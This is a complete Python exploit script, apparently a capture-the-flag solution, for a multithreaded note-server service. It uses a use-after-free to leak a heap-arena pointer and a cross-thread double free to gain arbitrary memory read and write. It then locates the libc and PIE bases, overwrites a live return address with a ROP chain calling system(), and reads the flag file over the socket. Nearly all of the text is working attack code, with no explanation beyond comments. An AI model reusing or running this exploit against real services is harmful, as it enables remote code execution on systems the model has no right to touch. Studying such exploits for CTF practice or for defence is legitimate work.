#!/usr/bin/env python3
from pwn import *
import os, struct, time, sys

context.clear(arch='amd64', os='linux')
# context.log_level = 'debug'

MAGIC = 0xBEEF1337
CTRL  = 0x2000
CH    = 0x10
CREATE, OPEN, EDIT, VIEW, CLOSE, LIST, RENAME, TRUNC, STAT, COPY = range(1, 11)

CONNS_OFF      = 0x4060
DO_VIEW_RET    = 0x1526      # return address after do_view() call inside handle_event
AT_PHDR_DELTA  = 0x40        # PIE base = AT_PHDR - e_phoff
ARENA_LIBC_PTR_OFF = 0x8a0   # non-main arena -> libc pointer on Ubuntu/glibc used here
HEAP_ARENA_OFF = 0x30
ARENA_NEXT_OFF = 0x870
MAIN_ARENA_OFF = 0x203ac0
LEAK_CONTENT_SIZES = (0x700, 0x780, 0x800)
LEAK_FREE_DELAY = float(os.environ.get('LEAK_FREE_DELAY', '0.1'))
PRIMITIVE_FLUSH_DELAY = float(os.environ.get('PRIMITIVE_FLUSH_DELAY', '1.0'))
PRIMITIVE_CONTENT_SIZES = tuple(
    int(x, 0) for x in os.environ.get('PRIMITIVE_CONTENT_SIZES', '0x58,0x60').split(',')
)
KEEPALIVE = []

def p32(x): return struct.pack('<I', x & 0xffffffff)
def p64_(x): return struct.pack('<Q', x & 0xffffffffffffffff)
def u64_(b): return struct.unpack('<Q', b[:8].ljust(8, b'\0'))[0]
def i32(b): return struct.unpack('<i', b[:4])[0]

RUN_ID = os.urandom(4).hex().encode()
_name_counter = 0

def uniq(tag):
    global _name_counter
    _name_counter += 1
    return (tag + b'_' + RUN_ID + b'_' + str(_name_counter).encode())[:31]

def recv_exact(r, n):
    data = b''
    while len(data) < n:
        chunk = r.recv(n - len(data), timeout=5)
        if not chunk:
            raise EOFError('socket closed')
        data += chunk
    return data

class Conn:
    def __init__(self, host, port):
        self.r = remote(host, port)

    def frame(self, op, data=b''):
        body = p32(CTRL | CH | op) + p32(len(data)) + data
        return p32(MAGIC) + p32(len(body)) + body

    def sendop(self, op, data=b'', want=False):
        self.r.send(self.frame(op, data))
        if not want:
            time.sleep(0.01)
            return None
        hdr = recv_exact(self.r, 8)
        magic, blen = struct.unpack('<II', hdr)
        body = recv_exact(self.r, blen)
        typ, size = struct.unpack('<II', body[:8])
        return body[8:]

    def create(self, name, token=b't', content=b''):
        payload  = name.ljust(32, b'\0')[:32]
        payload += token.ljust(32, b'\0')[:32]
        payload += p32(0) + p32(len(content)) + content
        return self.sendop(CREATE, payload)

    def open_note(self, name, token=b't'):
        payload  = name.ljust(32, b'\0')[:32]
        payload += token.ljust(32, b'\0')[:32]
        return self.sendop(OPEN, payload)

    def edit(self, data): return self.sendop(EDIT, data)
    def view(self): return self.sendop(VIEW, b'', True)
    def close_note(self): return self.sendop(CLOSE, b'')
    def stat(self): return self.sendop(STAT, b'', True)
    def list_with_payload(self, payload): return self.sendop(LIST, payload, True)
    def close_sock(self):
        try: self.r.close()
        except Exception: pass

class Primitive:
    def __init__(self, host, port, content_size=0x58):
        # Cross-thread double free on a 0x70 chunk.  A exits after freeing the
        # shared content, flushing its tcache back to the arena.  A fresh C can
        # then calloc() that chunk as a note struct while D still has a stale
        # open handle that can free the same address again.
        A = Conn(host, port)
        self.D = Conn(host, port)
        shared = uniq(b'SM')
        victim = uniq(b'XX')
        A.create(shared, content=b'S' * content_size)
        A.open_note(shared)
        self.D.open_note(shared)
        A.close_note()                      # P -> A tcache
        A.close_sock()                      # thread exit flushes P back to arena
        time.sleep(PRIMITIVE_FLUSH_DELAY)

        self.C = Conn(host, port)
        self.C.create(victim, content=b'')  # calloc(0x58) should return P
        self.C.open_note(victim)            # C.qword = P
        self.D.close_note()                 # P -> D tcache too

    def forge(self, size, buf):
        fake = b'F' * 64 + p32(0) + p32(size) + p64_(buf) + p64_(0)
        self.D.list_with_payload(fake)       # D malloc(0x58) returns P and writes fake struct

    def aar(self, addr, n):
        out = b''
        for off in range(0, n, 0x800):
            m = min(0x800, n - off)
            self.forge(m, addr + off)
            out += self.C.view()
        return out

    def aaw(self, addr, data):
        for off in range(0, len(data), 0x400):
            chunk = data[off:off + 0x400]
            self.forge(len(chunk), addr + off)
            self.C.edit(chunk)

def build_primitive(host, port, test_addr):
    last = None
    for content_size in PRIMITIVE_CONTENT_SIZES:
        log.info(f'testing primitive with content_size={content_size:#x}')
        try:
            prim = Primitive(host, port, content_size)
            probe = prim.aar(test_addr, 8)
            if len(probe) == 8:
                log.success(f'primitive ok, probe={u64_(probe):#x}')
                return prim
            log.warning(f'primitive variant {content_size:#x} returned {len(probe)} bytes: {probe[:16].hex()}')
        except Exception as e:
            last = e
            log.warning(f'primitive variant {content_size:#x} failed: {e!r}')
    raise RuntimeError(f'no working primitive variant; last error: {last!r}')

def leak_non_main_arena(host, port):
    # Large-content UAF leak.  Remote instances have shown slightly different
    # tcache behavior, so try a few valid sizes and keep the first real pointer.
    last = 0
    for size in LEAK_CONTENT_SIZES:
        A = Conn(host, port)
        B = Conn(host, port)
        n = uniq(b'N')
        g = uniq(b'G')
        v = uniq(b'V')

        A.create(n, content=b'N' * size)
        A.create(g, content=b'G' * size)     # guard: prevent top consolidation
        A.open_note(n)
        B.open_note(n)

        A.close_note()                       # free large content P
        A.stat()                             # wait until A.close_note() is handled
        A.create(v, content=b'V' * size)     # V.content reuses P
        A.open_note(v)
        st = A.stat()
        cur_size, cur_closed, _ = struct.unpack('<iii', st[:12])
        if cur_size != size or cur_closed != 0:
            log.warning(f'leak size {size:#x}: V did not open cleanly, trying next size')
            A.close_sock(); B.close_sock()
            continue
        B.close_note()                       # free P while V is still alive
        time.sleep(LEAK_FREE_DELAY)
        leak = A.view()

        ptrs = [u64_(leak[i:i + 8]) for i in range(0, min(len(leak), 0x40), 8)]
        last = ptrs[0]
        for ptr in ptrs:
            if (ptr >> 40) and (ptr & 0xfff) == 0x90:
                KEEPALIVE.extend([A, B])
                return ptr                   # non-main arena unsorted-bin pointer
        for ptr in ptrs:
            if ptr >> 40 and ptr & 0xfff not in (0x656, 0x4e4, 0x474):
                KEEPALIVE.extend([A, B])
                return ptr
        A.close_sock(); B.close_sock()
        log.warning(f'leak size {size:#x} returned filler; trying next size')
    return last

def find_elf_back(aar, ptr):
    page = ptr & ~0xfff
    for off in range(0, 0x400000, 0x1000):
        addr = page - off
        if aar(addr, 4) == b'\x7fELF':
            return addr
    raise RuntimeError('ELF base not found')

def get_libc_from_arena_chain(prim, arena_leak):
    arena = (arena_leak & ~0xffff) + HEAP_ARENA_OFF
    seen = set()
    for _ in range(32):
        if arena in seen:
            raise RuntimeError('main_arena not found in arena chain')
        seen.add(arena)
        nxt = u64_(prim.aar(arena + ARENA_NEXT_OFF, 8))
        if (nxt & 0xfff) != HEAP_ARENA_OFF:
            libc_base = nxt - MAIN_ARENA_OFF
            if prim.aar(libc_base, 4) != b'\x7fELF':
                raise RuntimeError(f'bad libc base candidate {libc_base:#x}')
            return libc_base
        arena = nxt
    raise RuntimeError('arena chain too long')

def get_pie_from_auxv(prim, libc):
    envp = u64_(prim.aar(libc.sym['environ'], 8))
    i = 0
    while u64_(prim.aar(envp + i * 8, 8)) != 0:
        i += 1
        if i > 4096:
            raise RuntimeError('envp scan failed')
    auxv = envp + (i + 1) * 8
    for j in range(128):
        typ = u64_(prim.aar(auxv + j * 16, 8))
        val = u64_(prim.aar(auxv + j * 16 + 8, 8))
        if typ == 3:                         # AT_PHDR
            return val - AT_PHDR_DELTA
    raise RuntimeError('AT_PHDR not found')

def main():
    if len(sys.argv) < 4:
        print(f'usage: {sys.argv[0]} HOST PORT ./libc.so.6')
        sys.exit(1)
    host, port, libc_path = sys.argv[1], int(sys.argv[2]), sys.argv[3]
    libc = ELF(libc_path, checksec=False)
    rop  = ROP(libc)

    log.info('leaking non-main arena...')
    arena_leak = leak_non_main_arena(host, port)
    if arena_leak == 0x5656565656565656:
        raise RuntimeError('leak returned filler bytes; restart the remote instance and rerun once')
    arena_page = arena_leak & ~0xfff
    log.success(f'arena leak = {arena_leak:#x}')

    log.info('building arbitrary read/write primitive...')
    prim = build_primitive(host, port, arena_leak)

    libc.address = get_libc_from_arena_chain(prim, arena_leak)
    log.success(f'libc base = {libc.address:#x}')

    pie = get_pie_from_auxv(prim, libc)
    log.success(f'PIE base = {pie:#x}')

    conns = prim.aar(pie + CONNS_OFF, 0x1800)
    active = []
    for i in range(256):
        off = i * 24
        fd  = i32(conns[off:off+4])
        act = i32(conns[off+4:off+8])
        th  = u64_(conns[off+8:off+16])
        op  = u64_(conns[off+16:off+24])
        if act or fd != -1 or op:
            active.append((i, fd, act, th, op))

    target = max((x for x in active if x[4] != 0), key=lambda x: x[0])
    idx, fd, act, pthread_t, open_ptr = target
    log.success(f'target conn idx={idx}, fd={fd}, pthread_t={pthread_t:#x}, open_ptr={open_ptr:#x}')

    cmd = f'/bin/cat /home/pwn/flag 1>&{fd} 2>&{fd}\x00'.encode()
    cmd_addr = pie + 0x5900
    prim.aaw(cmd_addr, cmd)
    log.info(f'command @ {cmd_addr:#x}: {cmd!r}')

    # Snapshot the current connection thread stack while do_view() is active.
    stack_start = pthread_t - 0x9000
    stack_dump = prim.aar(stack_start, 0x9000)
    active_view_ret = pie + DO_VIEW_RET
    slots = [stack_start + off for off in range(0, len(stack_dump) - 8, 8)
             if u64_(stack_dump[off:off+8]) == active_view_ret]
    if not slots:
        raise RuntimeError('no active do_view return slot found')
    slot_index = int(os.environ.get('RET_SLOT_INDEX', '0'))
    ret_slot = slots[slot_index]
    log.info(f'candidate return slots = {[hex(x) for x in slots[:6]]}')
    log.success(f'ROP return slot = {ret_slot:#x}')

    pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0] + libc.address
    ret     = rop.find_gadget(['ret'])[0] + libc.address
    chain = flat(ret, pop_rdi, cmd_addr, libc.sym['system'])

    log.info('overwriting active do_edit return address...')
    prim.aaw(ret_slot, chain)

    # If the ROP succeeds, system("/bin/cat ... 1>&fd 2>&fd") writes back here.
    data = prim.C.r.recvrepeat(2)
    if data:
        sys.stdout.buffer.write(data)
        sys.stdout.buffer.flush()
    prim.C.r.interactive()

if __name__ == '__main__':
    main()
